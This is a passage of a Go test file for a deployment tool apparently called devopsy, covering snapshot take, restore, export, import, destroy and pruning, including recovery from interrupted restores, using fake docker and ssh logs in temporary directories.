func TestSnapshotLeftoverLines(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	base := filepath.Join(s.root, "shop", "prod")
	record := filepath.Join(base, ".devopsy-sync.services")
	write(t, record, "snapshot 20261025000000 db\nsnapshot 20261025000000 app\n", 0o644)
	write(t, s.log+".stopped.shop-prod", "db\napp\n", 0o644)
	out, code := s.run(nil, "@prod", "--release")
	docker, _ := s.logs()
	if code != 0 || !strings.Contains(out, "starting db and app: snapshot 20261025000000, cut off, left them stopped") || !strings.Contains(docker, "start db app") || fileExists(record) {
		t.Errorf("settled (%d), record %q:\n%s\n%s", code, readString(record), out, docker)
	}

	// Marked: the lines stay, the services down.
	write(t, record, "snapshot 20261025000000 db\n", 0o644)
	write(t, filepath.Join(base, remote.SyncIncompleteFile), "2026-10-25 00:00:00\t20261024000000\trestore\tthe restore of snapshot 20261024000000 did not complete\n", 0o644)
	out, code = s.run(nil, "@prod", "--export", "db")
	if !strings.Contains(readString(record), "snapshot 20261025000000 db") || strings.Contains(out, "left stopped") {
		t.Errorf("a marked environment's lines (%d), record %q:\n%s", code, readString(record), out)
	}

	// A line naming a service the current release no longer has (a
	// release killed between its switch and release-record live, its code
	// without the service): compose start refuses a service it lacks, as
	// restoreServices knows. The rest starts and the line goes, or every
	// export, sync, take and restore of the environment fails at its
	// settle until someone edits the record by hand.
	os.Remove(filepath.Join(base, remote.SyncIncompleteFile))
	write(t, record, "snapshot 20261025000000 db\nsnapshot 20261025000000 worker\n", 0o644)
	write(t, s.log+".stopped.shop-prod", "db\n", 0o644)
	s.logs()
	out, code = s.run(nil, "@prod", "--export", "db")
	docker, _ = s.logs()
	if code != 0 || !strings.Contains(docker, "start db") || fileExists(record) {
		t.Errorf("a snapshot line of a service the release lacks (%d), record %q:\n%s\n%s", code, readString(record), out, docker)
	}
}

// A restore's mark refuses what a sync's or an import's does, with its
// own ways out (the restore again, another snapshot), and keeps the
// snapshot it names.
func TestRestoreMark(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	base := filepath.Join(s.root, "shop", "prod")
	write(t, filepath.Join(base, remote.SyncIncompleteFile), "2026-10-25 00:00:00\t"+m[1]+"\trestore\tit failed or was cut after its first write: its data may be partial\n", 0o644)
	s.logs()
	for args, want := range map[string]string{
		"--release":                             "the restore of snapshot " + m[1] + " into @prod did not complete",
		"--import db --yes":                     "the restore of snapshot " + m[1] + " into @prod did not complete, and only a restore completes it: nothing imported",
		"--import db --resolved --yes":          "--resolved is for imports",
		"--snapshot":                            "the restore of snapshot " + m[1] + " into @prod did not complete",
		"--snapshots remove " + m[1] + " --yes": "the restore of snapshot " + m[1] + " did not complete: it stays",
	} {
		o, c := s.run(nil, append([]string{"@prod"}, strings.Fields(args)...)...)
		if c == 0 || !strings.Contains(o, want) {
			t.Errorf("%s (%d):\n%s", args, c, o)
		}
	}
	if !strings.Contains(readString(filepath.Join(base, remote.SyncIncompleteFile)), "restore") {
		t.Errorf("the mark went")
	}
	if out, code := s.run(nil, "@prod", "--status"); code != statusWarned || strings.Count(out, "the restore of snapshot "+m[1]+" did not complete") != 1 {
		t.Errorf("--status (%d), the mark said once:\n%s", code, out)
	}
}

// --destroy says how many snapshots go, frees their bookmarks with the
// releases', and removes them with everything else, the mirror (root's)
// emptied as root first.
func TestSnapshotDestroy(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.mirrored("prod")
	s.releaseProd(nil)
	for range 2 {
		if out, code := s.run(nil, "@prod", "--snapshot"); code != 0 {
			t.Fatalf("take (%d):\n%s", code, out)
		}
	}
	s.logs()
	out, code := s.run(nil, "@prod", "--destroy")
	if code == 0 || !strings.Contains(out, "and its 2 snapshots") {
		t.Errorf("--destroy's prompt (%d):\n%s", code, out)
	}
	// Its count's session is bounded: a dead host never holds the prompt.
	if _, ssh := s.logs(); !strings.Contains(ssh, "ConnectTimeout=") {
		t.Errorf("--destroy's count, unbounded:\n%s", ssh)
	}
	// One snapshot's listing names an image of its own, which a container
	// of another project uses: its removal cannot take the name, so it
	// goes to the project's record (images.LeftFile), as the releases'
	// removals record theirs, for the next pruning to retry; else the
	// name outlives the environment for good.
	snaps := filepath.Join(s.root, "shop", "prod", "snapshots")
	ents, _ := os.ReadDir(snaps)
	var id string
	for _, e := range ents {
		if remote.ReleaseIDFormat.MatchString(e.Name()) {
			id = e.Name()
			break
		}
	}
	if id == "" {
		t.Fatalf("no snapshot in %s", snaps)
	}
	write(t, filepath.Join(snaps, id, images.ListFile), "mariadb@sha256:snap\tsha256:snap\tdb\tpulled\tmariadb@sha256:snap\t\n", 0o644)
	env := []string{"FAKE_IMAGES=sha256:snap=mariadb@sha256:snap", "FAKE_NAMES=mariadb@sha256:snap=sha256:snap", "FAKE_USERS=shop-other"}
	out, code = s.run(env, "@prod", "--destroy", "--yes")
	docker, _ := s.logs()
	if code != 0 || fileExists(filepath.Join(s.root, "shop", "prod")) || !strings.Contains(docker, "-mirror ") {
		t.Errorf("--destroy (%d):\n%s\n%s", code, out, docker)
	}
	if left := readString(filepath.Join(s.root, "shop", images.LeftFile)); strings.Contains(out, "could not record") || !strings.Contains(left, "mariadb@sha256:snap\tsha256:snap") {
		t.Errorf("snapshot %s's mariadb@sha256:snap, which a container of shop-other uses, is not recorded for the next pruning:\n%s\nrecord:\n%s", id, out, left)
	}
}

// --no-code: the snapshot's data under the current release, which stays
// current, its run step run again; refused, naming each mismatch, when
// the current labels do not fit the snapshot's.
func TestSnapshotRestoreNoCode(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	id := m[1]
	current := s.current("prod")
	// What it asks before: no release is made.
	if out, code := s.run(nil, "@prod", "--snapshots", "restore", id, "--no-code"); code == 0 || !strings.Contains(out, "under its current release") || strings.Contains(out, "as a new release") {
		t.Errorf("--no-code's prompt (%d) says it restores as a new release:\n%s", code, out)
	}
	write(t, filepath.Join(s.mnt("prod"), "storage", "file.txt"), "changed\n", 0o644)
	s.logs()
	out, code = s.run(nil, "@prod", "--snapshots", "restore", id, "--no-code", "--yes")
	docker, _ := s.logs()
	if code != 0 || readString(filepath.Join(s.mnt("prod"), "storage", "file.txt")) != "from prod\n" || s.current("prod") != current || !strings.Contains(out, "deploy in shop-prod") {
		t.Fatalf("--no-code (%d), current %s (was %s):\n%s\n%s", code, s.current("prod"), current, out, docker)
	}
	if i, j := strings.Index(docker, "stop db app"), strings.Index(docker, "-extract-"); i < 0 || j < i {
		t.Errorf("stopped before the extraction:\n%s", docker)
	}
	// The fake's deploy starts nothing: what the restore stopped, running
	// before it, is started once the run step ended, as a release's
	// snapshot does (startLeftDown), never left down with its record gone.
	if down := strings.Fields(readString(s.log + ".stopped.shop-prod")); len(down) > 0 {
		t.Errorf("--no-code: %v left stopped after the run step, the record %q:\n%s", down, readString(filepath.Join(s.root, "shop", "prod", ".devopsy-sync.services")), out)
	}

	// db without data now: the snapshot does not fit.
	s.labels("FAKE_DB=none")
	out, code = s.run(nil, "@prod", "--snapshots", "restore", id, "--no-code", "--yes")
	docker, _ = s.logs()
	if code == 0 || !strings.Contains(out, "snapshot "+id+" does not fit the current release's labels: nothing restored") || !strings.Contains(out, "the snapshot has data for db, which the current release has no service with data of") || strings.Contains(docker, " stop ") {
		t.Errorf("a mismatch (%d):\n%s\n%s", code, out, docker)
	}
}

// A --no-code restore of a snapshot that records no versions brings back
// data of no known version: its history starts over, so the next release
// adopts its label, never compared with what ran on the data it replaced.
func TestSnapshotRestoreNoVersions(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	base := filepath.Join(s.root, "shop", "prod")
	write(t, filepath.Join(base, "snapshots", m[1], remote.SnapshotData, "images"), "", 0o600)
	history := filepath.Join(base, images.HistoryFile)
	write(t, history, "1\tdb\tran\ty\tsha256:new\t\t12\tlatest\n", 0o644)
	out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1], "--no-code", "--yes")
	if code != 0 {
		t.Fatalf("--no-code (%d):\n%s", code, out)
	}
	if h := readString(history); strings.Contains(h, "\t12\t") {
		t.Errorf("the replaced data's version is still in its history:\n%s", h)
	}
}

// A --no-code restore --with-env lands under the variables it leaves, as
// its check reads them (the snapshot's): its listing takes the version
// they give, never the one in the file it replaces.
func TestSnapshotRestoreLandsWithItsEnv(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	env := filepath.Join(s.root, "shop", "prod", "shared", ".env")
	write(t, env, "FAKE_DB_VERSION=11\n", 0o600)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	write(t, env, "FAKE_DB_VERSION=12\n", 0o600)
	s.logs()
	out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1], "--no-code", "--with-env", "--yes")
	if code != 0 {
		t.Fatalf("--no-code --with-env (%d):\n%s", code, out)
	}
	list := readString(releaseFile(t, filepath.Join(s.root, "shop", "prod", "current"), images.ListFile))
	var db string
	for _, l := range strings.Split(list, "\n") {
		if f := strings.Split(l, "\t"); len(f) > 2 && f[2] == "db" {
			db = l
		}
	}
	if f := strings.Split(db, "\t"); len(f) < 8 || f[7] != "11" {
		t.Errorf("db's listing after the restore: %q\n%s", db, out)
	}
}

// --snapshots export writes one tar, which --snapshots import stores as
// a snapshot of the environment under a new id, restorable as any; one
// that is no snapshot, or into an environment with no current release,
// is refused.
// An export holds its snapshot's directory locked, never the
// environment's snapshot lock to its end: a take meanwhile goes on
// without waiting (an export lasts as long as its pipe, an upload to a
// bucket say), and a removal leaves the snapshot being exported, said;
// once the export ended, it goes. The real flock (Linux).
func TestSnapshotExportLocksItsSnapshot(t *testing.T) {
	t.Parallel()
	flock, err := exec.LookPath("flock")
	if err != nil {
		t.Skip("no flock")
	}
	real := []string{"FAKE_REAL_FLOCK=" + flock}
	s := newSyncSetup(t)
	s.releaseProd(nil)
	// More than a pipe holds, so the export blocks on its reader.
	big := make([]byte, 1<<20)
	if _, err := rand.Read(big); err != nil {
		t.Fatal(err)
	}
	write(t, filepath.Join(s.mnt("prod"), "storage", "big.bin"), string(big), 0o644)
	out, code := s.run(real, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	cmd := exec.Command(binary, "@prod", "--snapshots", "export", m[1])
	cmd.Dir = s.project
	cmd.Env = append(append([]string{}, s.env...), real...)
	cmd.SysProcAttr = &syscall.SysProcAttr{Setsid: true}
	pipe, err := cmd.StdoutPipe()
	if err != nil {
		t.Fatal(err)
	}
	var errs bytes.Buffer
	cmd.Stderr = &errs
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	// The export holds the snapshot once its tar has started writing.
	first := make([]byte, 1)
	if _, err := io.ReadFull(pipe, first); err != nil {
		t.Fatalf("the export wrote nothing (%v):\n%s", err, errs.String())
	}
	start := time.Now()
	if out, code := s.run(real, "@prod", "--snapshot"); code != 0 || strings.Contains(out, "waiting for") || time.Since(start) > 30*time.Second {
		t.Errorf("a take while an export runs (%d, %v):\n%s", code, time.Since(start), out)
	}
	if out, code := s.run(real, "@prod", "--snapshots", "remove", m[1], "--yes"); !strings.Contains(out, "snapshot "+m[1]+" is being exported: it stays") || !fileExists(filepath.Join(s.root, "shop", "prod", "snapshots", m[1])) {
		t.Errorf("a removal while the export runs (%d):\n%s", code, out)
	}
	rest, _ := io.ReadAll(pipe)
	if err := cmd.Wait(); err != nil || len(rest) < len(big) {
		t.Fatalf("the export (%v, %d bytes):\n%s", err, len(rest)+1, errs.String())
	}
	if out, code := s.run(real, "@prod", "--snapshots", "remove", m[1], "--yes"); code != 0 || fileExists(filepath.Join(s.root, "shop", "prod", "snapshots", m[1])) {
		t.Errorf("a removal once the export ended (%d):\n%s", code, out)
	}
}

func TestSnapshotExportImport(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	// By its start, as restore takes it.
	exported, errs, code := s.runIO(nil, nil, "@prod", "--snapshots", "export", m[1][:12])
	if code != 0 || !strings.Contains(strings.Join(tarNamesOf(t, exported), " "), m[1]+"/data/mnt.db.tar.zst") {
		t.Fatalf("export (%d):\n%s", code, errs)
	}
	write(t, filepath.Join(s.mnt("prod"), "storage", "file.txt"), "changed\n", 0o644)
	// No room: an import checks the tars alone, never the space a restore
	// of them needs (that restore warns).
	_, errs, code = s.runIO([]string{"FAKE_FREE_KB=0", "FAKE_DU=0"}, exported, "@prod", "--snapshots", "import")
	im := regexp.MustCompile(`imported snapshot ` + m[1] + ` as ([0-9]{14})`).FindStringSubmatch(errs)
	if code != 0 || im == nil || im[1] == m[1] || strings.Contains(errs, "may not fit") {
		t.Fatalf("import (%d):\n%s", code, errs)
	}
	if !regexp.MustCompile(`devopsy @\S+ --snapshots restore ` + im[1]).MatchString(errs) {
		t.Errorf("the import's restore line names no address:\n%s", errs)
	}
	taken := filepath.Join(s.root, "shop", "prod", "releases", m[2], remote.CodeDir)
	if out, code := s.run(nil, "@prod", "--snapshots", "restore", im[1], "--yes"); code != 0 || readString(filepath.Join(s.mnt("prod"), "storage", "file.txt")) != "from prod\n" {
		t.Errorf("a restore of the imported snapshot (%d):\n%s", code, out)
	}
	// The restored release's code has the modes of the release taken
	// (git's, Pack's), as a restore of the snapshot never exported does:
	// the deploy user extracts the import (tar's umask, 077 there), and a
	// container running as 10001 reads its bind-mounted files and a build
	// copies them as they are.
	restored := filepath.Join(s.root, "shop", "prod", "current")
	for _, f := range []string{".devopsy", ".devopsy/compose.yaml", ".devopsy/commands/deploy"} {
		want, err1 := os.Stat(filepath.Join(taken, f))
		got, err2 := os.Stat(filepath.Join(restored, f))
		if err1 != nil || err2 != nil || got.Mode() != want.Mode() {
			t.Errorf("%s after a restore of the imported snapshot: %v, taken as %v (%v %v)", f, got.Mode(), want.Mode(), err2, err1)
		}
	}
	if _, errs, code := s.runIO(nil, []byte("not a tar"), "@prod", "--snapshots", "import"); code == 0 || !strings.Contains(errs, "nothing imported") {
		t.Errorf("no snapshot on stdin (%d):\n%s", code, errs)
	}
	if _, errs, code := s.runIO(nil, exported, "@solo", "--snapshots", "import"); code == 0 || !strings.Contains(errs, "has no current release\ndevopsy: | to fix it:\ndevopsy: | release it first, then import the snapshot") {
		t.Errorf("into an environment never released (%d):\n%s", code, errs)
	}
}

// A snapshot imported into another environment (prod's into solo, a copy
// of prod to test on; a move to another server imports into one too)
// restores whole there: its own images, gone, are built again from its
// code, as a rollback whose image went does. Here the project's images
// are all its own (compose names them after the project: shop-prod-app),
// so the import's cut of the listing to the current release's services
// and repositories keeps nothing of shop-solo's, and the restore's
// release must not be refused for listing no images.
//
// The restored release's config lines are solo's, computed from the snapshot's config, never
// prod's as the snapshot's release had them. And into an environment the snapshot's config
// does not have, the restore is refused with the config's own error before anything stops,
// its release not left behind.
func TestSnapshotImportIntoAnotherEnvironmentRestores(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.envConfig("prod", "{env: {WHO: prod}}")
	s.envConfig("solo", "{env: {WHO: solo}}")
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	exported, errs, code := s.runIO(nil, nil, "@prod", "--snapshots", "export", m[1])
	if code != 0 {
		t.Fatalf("export (%d):\n%s", code, errs)
	}
	if out, code := s.run(nil, "@solo", "--release"); code != 0 {
		t.Fatalf("solo release (%d):\n%s", code, out)
	}
	_, errs, code = s.runIO(nil, exported, "@solo", "--snapshots", "import")
	im := regexp.MustCompile(`imported snapshot ` + m[1] + ` as ([0-9]{14})`).FindStringSubmatch(errs)
	if code != 0 || im == nil {
		t.Fatalf("import into solo (%d):\n%s", code, errs)
	}
	out, code = s.run(nil, "@solo", "--snapshots", "restore", im[1], "--yes")
	if code != 0 || readString(filepath.Join(s.mnt("solo"), "storage", "file.txt")) != "from prod\n" {
		t.Errorf("a full restore in solo of the snapshot imported from prod (%d):\n%s", code, out)
	}
	restored := readString(filepath.Join(s.root, "shop", "solo", s.current("solo"), remote.TargetEnvFile))
	if !strings.Contains(restored, cli.OriginLine("environments: solo in config.yaml")+"\nWHO='solo'\n") || strings.Contains(restored, "WHO='prod'") || !strings.Contains(restored, "DEVOPSY_ENVIRONMENT='solo'\n") {
		t.Errorf("the release restored in solo from prod's snapshot, its config lines not solo's:\n%s", restored)
	}

	// An environment made since, which the snapshot's config does not have.
	conf := filepath.Join(s.dot, "config.yaml")
	write(t, conf, readString(conf)+"  late: {}\n", 0o644)
	if out, code := s.run(nil, "@late", "--release"); code != 0 {
		t.Fatalf("late release (%d):\n%s", code, out)
	}
	_, errs, code = s.runIO(nil, exported, "@late", "--snapshots", "import")
	if im = regexp.MustCompile(`imported snapshot ` + m[1] + ` as ([0-9]{14})`).FindStringSubmatch(errs); code != 0 || im == nil {
		t.Fatalf("import into late (%d):\n%s", code, errs)
	}
	was := s.current("late")
	s.logs()
	out, code = s.run(nil, "@late", "--snapshots", "restore", im[1], "--yes")
	docker, _ := s.logs()
	releases, _ := os.ReadDir(filepath.Join(s.root, "shop", "late", "releases"))
	if code == 0 || !strings.Contains(out, "devopsy: error: snapshot "+im[1]+"'s config.yaml does not give the variables for @late: nothing restored\ndevopsy: | no environment \"late\" in ") || !strings.Contains(out, "$ devopsy @late --snapshots restore "+im[1]+" --no-code\n") ||
		strings.Contains(docker, " stop ") || s.current("late") != was || len(releases) != 1 {
		t.Errorf("a restore into an environment the snapshot's config lacks (%d), %d releases, docker:\n%s\n%s", code, len(releases), docker, out)
	}
}

// A release snapshot imported elsewhere (another environment, another
// server: a move) belongs to a release that is not there: it stays a
// snapshot to restore, never pruned at the next take as one whose release
// went.
func TestSnapshotImportReleaseKind(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.snapshotted("prod", "true", false)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@prod", "--release"); code != 0 {
		t.Fatalf("second release (%d):\n%s", code, out)
	}
	snaps := snapshotPaths{snaps: filepath.Join(s.root, "shop", "prod", "snapshots")}
	var rs []releaseSnapshot
	for start := time.Now(); time.Since(start) < startWait; time.Sleep(100 * time.Millisecond) {
		if rs = releaseSnapshots(snaps); len(rs) == 1 {
			break
		}
	}
	if len(rs) != 1 {
		t.Fatalf("release snapshots %+v, want one", rs)
	}
	exported, errs, code := s.runIO(nil, nil, "@prod", "--snapshots", "export", rs[0].id)
	if code != 0 {
		t.Fatalf("export (%d):\n%s", code, errs)
	}
	if out, code := s.run(nil, "@solo", "--release"); code != 0 {
		t.Fatalf("solo's release (%d):\n%s", code, out)
	}
	_, errs, code = s.runIO(nil, exported, "@solo", "--snapshots", "import")
	im := regexp.MustCompile(`imported snapshot ` + rs[0].id + ` as ([0-9]{14})`).FindStringSubmatch(errs)
	if code != 0 || im == nil {
		t.Fatalf("import (%d):\n%s", code, errs)
	}
	out, code := s.run(nil, "@solo", "--snapshot")
	if code != 0 {
		t.Fatalf("solo's take (%d):\n%s", code, out)
	}
	if !fileExists(filepath.Join(s.root, "shop", "solo", "snapshots", im[1], remote.SnapshotManifest)) {
		t.Errorf("the imported snapshot %s went at the next take:\n%s", im[1], out)
	}
}

// --snapshots says how the last take copied, never how a snapshot
// imported from elsewhere was taken there: one taken by reflinks on prod,
// imported into solo, whose takes write their tars stopped.
func TestSnapshotsLineImported(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run([]string{"FAKE_REFLINK=1"}, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("prod's take (%d):\n%s", code, out)
	}
	exported, errs, code := s.runIO(nil, nil, "@prod", "--snapshots", "export", m[1])
	if code != 0 {
		t.Fatalf("export (%d):\n%s", code, errs)
	}
	if out, code := s.run(nil, "@solo", "--release"); code != 0 {
		t.Fatalf("solo's release (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@solo", "--snapshot"); code != 0 {
		t.Fatalf("solo's take (%d):\n%s", code, out)
	}
	if _, errs, code := s.runIO(nil, exported, "@solo", "--snapshots", "import"); code != 0 {
		t.Fatalf("import (%d):\n%s", code, errs)
	}
	if out, code := s.run(nil, "@solo", "--snapshots"); code != 0 || strings.Contains(out, "cloned the data by reflinks") {
		t.Errorf("solo's last take wrote its tars stopped (%d):\n%s", code, out)
	}
}

// tarNamesOf are the member names of the tar data.
func tarNamesOf(t *testing.T, data []byte) []string {
	t.Helper()
	var names []string
	for tr := tar.NewReader(bytes.NewReader(data)); ; {
		h, err := tr.Next()
		if err == io.EOF {
			return names
		}
		if err != nil {
			t.Fatal(err)
		}
		names = append(names, strings.TrimSuffix(h.Name, "/"))
	}
}

// A child a restore left marked: a sync clears it only by copying every
// service of the snapshot, all of each (the child's list names them); a
// parent whose copy leaves one out is refused before anything stops.
func TestSyncRestoreMark(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release"); code != 0 {
		t.Fatalf("dev (%d):\n%s", code, out)
	}
	out, code := s.run(nil, "@dev", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	mark := filepath.Join(s.root, "shop", "dev", remote.SyncIncompleteFile)
	write(t, mark, "2026-10-25 00:00:00\t"+m[1]+"\trestore\tthe restore of snapshot "+m[1]+" did not complete\n", 0o644)
	s.logs()
	// prod copies app as nothing: app's storage stays half restored.
	write(t, s.log+".shop-prod", "FAKE_APP=keep\n", 0o644)
	out, code = s.run(nil, "@dev", "--sync", "--yes")
	docker, _ := s.logs()
	if code == 0 || !strings.Contains(out, "a restore into the child did not complete, and the parent does not copy all of app") || parentChanged(docker) {
		t.Errorf("a sync leaving app out (%d):\n%s\n%s", code, out, docker)
	}
	os.Remove(s.log + ".shop-prod")
	// The cut restore's extracting containers go with the child's prepare,
	// this environment's only.
	write(t, s.log+".shop-dev", "FAKE_LEFT='devopsy-import-shop-dev-42-extract-0:shop-dev:import devopsy-import-shop-dev-eu-42-extract-0:shop-dev-eu:import'\n", 0o644)
	if out, code := s.run(nil, "@dev", "--sync", "--yes"); code != 0 || fileExists(mark) {
		t.Errorf("a sync copying it all (%d), marked %v:\n%s", code, fileExists(mark), out)
	}
	if docker, _ := s.logs(); !strings.Contains(docker, "rm -f devopsy-import-shop-dev-42-extract-0\n") || strings.Contains(docker, "shop-dev-eu-42") {
		t.Errorf("a sync over a restore's mark: the cut restore's containers:\n%s", docker)
	}
}

// A restore cut after its first write keeps what it stopped down, the
// environment marked (a restore's mark, its snapshot named), the
// release not live; the same restore again empties and extracts it all,
// clears the mark, and leaves no stop lines in the record: the cut one's
// name services its run step starts.
func TestSnapshotRestoreCut(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	current := s.current("prod")
	base := filepath.Join(s.root, "shop", "prod")
	s.logs()
	out, code = s.run([]string{"FAIL_TAR=2"}, "@prod", "--snapshots", "restore", m[1], "--yes")
	docker, _ := s.logs()
	mark := readString(filepath.Join(base, remote.SyncIncompleteFile))
	if code == 0 || !strings.Contains(mark, "\t"+m[1]+"\trestore\t") || s.current("prod") != current || strings.Contains(docker[strings.Index(docker, "stop db app"):], " start ") {
		t.Fatalf("a cut restore (%d), mark %q, current %s (was %s):\n%s\n%s", code, mark, s.current("prod"), current, out, docker)
	}
	if !regexp.MustCompile(`restore it again:\n.*\$ devopsy @\S+ --snapshots restore ` + m[1]).MatchString(out) {
		t.Errorf("the cut restore's way out not said:\n%s", out)
	}
	// The cut restore's extracting containers (a devopsy killed outright
	// leaves them writing) go first, this environment's only.
	write(t, s.log+".shop-prod", "FAKE_LEFT='devopsy-import-shop-prod-42-extract-0:shop-prod:import devopsy-import-shop-prod-eu-42-extract-0:shop-prod-eu:import'\n", 0o644)
	out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1], "--yes")
	if code != 0 || fileExists(filepath.Join(base, remote.SyncIncompleteFile)) || s.current("prod") == current {
		t.Errorf("the restore again (%d), marked %v:\n%s", code, fileExists(filepath.Join(base, remote.SyncIncompleteFile)), out)
	}
	if docker, _ := s.logs(); !strings.Contains(docker, "rm -f devopsy-import-shop-prod-42-extract-0\n") || strings.Contains(docker, "shop-prod-eu-42") {
		t.Errorf("the restore again: the cut one's containers:\n%s", docker)
	}
	os.Remove(s.log + ".shop-prod")
	if rec := readString(filepath.Join(base, ".devopsy-sync.services")); strings.Contains(rec, "stop ") {
		t.Errorf("the cut restore's stop lines left after the complete one:\n%s", rec)
	}
}

// A restore's failure after its mark says the services stay down and
// gives the ways out, whichever step failed: moving --with-env's files into
// place, and reading what the data lands with.
func TestSnapshotRestoreFailsAfterMark(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	base := filepath.Join(s.root, "shop", "prod")
	said := func(what string, env []string, args ...string) {
		t.Helper()
		out, code := s.run(env, append([]string{"@prod", "--snapshots", "restore", m[1], "--yes"}, args...)...)
		if code == 0 || !strings.Contains(readString(filepath.Join(base, remote.SyncIncompleteFile)), "\t"+m[1]+"\trestore\t") {
			t.Errorf("%s (%d), no mark:\n%s", what, code, out)
		}
		if !strings.Contains(out, ": the services stay down") || !regexp.MustCompile(`restore it again:\n.*\$ devopsy @\S+ --snapshots restore `+m[1]).MatchString(out) {
			t.Errorf("%s: the services staying down, or the ways out, not said:\n%s", what, out)
		}
	}
	// A directory where the file it moves into place goes.
	restoring := filepath.Join(base, "shared", ".env.restoring")
	if err := os.MkdirAll(restoring, 0o755); err != nil {
		t.Fatal(err)
	}
	said("the --with-env copy", nil, "--with-env")
	if err := os.Remove(restoring); err != nil {
		t.Fatal(err)
	}
	said("the landing's settings", []string{"FAKE_EXTRACT_BREAK=" + filepath.Join(filepath.Dir(s.root), "home", "config.yaml")})
}

// A take that would not fit refuses before anything stops, naming the
// sizes, and exits 1, as any command that ran and failed: a check's
// refusal code is between devopsy's pieces (remote.CheckCodesEnv).
func TestSnapshotSpace(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	// 2^40 kB a path: more than any test machine has.
	out, code := s.run([]string{"FAKE_DU=1099511627776"}, "@prod", "--snapshot")
	docker, _ := s.logs()
	if code != 1 || !strings.Contains(out, "not enough space for a snapshot at") || !strings.Contains(out, "nothing stopped") || strings.Contains(docker, " stop ") ||
		!strings.Contains(out, "| make room there: remove snapshots it no longer needs") {
		t.Errorf("too big (%d):\n%s\n%s", code, out, docker)
	}
	// By reflinks, the room the clone may need as the services write is
	// said too.
	if out, _ := s.run([]string{"FAKE_DU=1099511627776", "FAKE_REFLINK=1"}, "@prod", "--snapshot"); !strings.Contains(out, "the clone takes room as the services write") {
		t.Errorf("by reflinks, the clone's room not said:\n%s", out)
	}
}

// Pruning after a take never removes the snapshot a restore's mark names:
// a restore that did not complete is run again from it (a take's tar
// runs under the snapshot lock alone, after the release lock went, so a
// restore may be writing meanwhile).
func TestPruneKeepsRestoreMarkedSnapshot(t *testing.T) {
	t.Parallel()
	base := t.TempDir()
	p := snapshotPaths{base: base, snaps: filepath.Join(base, "snapshots"), mirror: filepath.Join(base, "snapshots", remote.SnapshotMirror)}
	ids := []string{"20261025000001", "20261025000002", "20261025000003", "20261025000004"}
	for _, id := range ids {
		write(t, filepath.Join(p.snaps, id, remote.SnapshotManifest), "format\t1\nkind\tmanual\n", 0o600)
	}
	mark := filepath.Join(base, remote.SyncIncompleteFile)
	write(t, mark, remote.IncompleteLine("2026-10-25 00:00:00", ids[0], remote.IncompleteRestore, "the restore of snapshot "+ids[0]+" did not complete", ""), 0o644)
	var removed []string
	remove := func(id, _, _ string) bool { removed = append(removed, id); return true }
	pruneSnapshots(p, remove)
	if !slices.Equal(removed, ids[1:2]) {
		t.Errorf("pruned %v: the oldest past the keep but the one the restore's mark names (%s)", removed, ids[0])
	}
	// A mark that does not read may name any of them: none is pruned.
	if err := os.Remove(mark); err != nil {
		t.Fatal(err)
	}
	if err := os.Mkdir(mark, 0o755); err != nil {
		t.Fatal(err)
	}
	removed = nil
	pruneSnapshots(p, remove)
	if len(removed) != 0 {
		t.Errorf("with a mark that does not read, pruned %v", removed)
	}
